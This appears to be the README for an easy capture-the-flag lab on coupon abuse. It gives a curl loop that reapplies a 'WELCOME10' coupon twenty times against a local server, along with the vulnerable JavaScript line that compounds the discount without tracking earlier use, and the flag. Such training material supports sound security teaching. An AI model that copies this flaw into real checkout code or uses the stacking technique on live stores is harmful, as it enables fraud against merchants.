# Coupon/Discount Abuse — Easy

**Category:** 08-business-logic
**Flag:** `FLAG{coupon_abuse_easy_ok}` (returned once the cart total drops under $20 from repeated stacking)

## Objective

`WELCOME10` is meant to apply once. Nothing stops you from applying it
again. And again.

## Run

```bash
./run.sh   # port 16101
```

## Curl

```bash
for i in $(seq 1 20); do
  curl -s -X POST http://localhost:16101/api/apply-coupon -H 'Content-Type: application/json' -d '{"code":"WELCOME10"}'
  echo
done
```

## The Bug

```js
cart.total = cart.total * (1 - COUPON_PERCENT_OFF / 100);   // 🚨 nothing tracks whether this coupon already ran
```

Each call reapplies 10% off the CURRENT total, compounding —
`/api/apply-coupon` has no concept of "already used" at all.
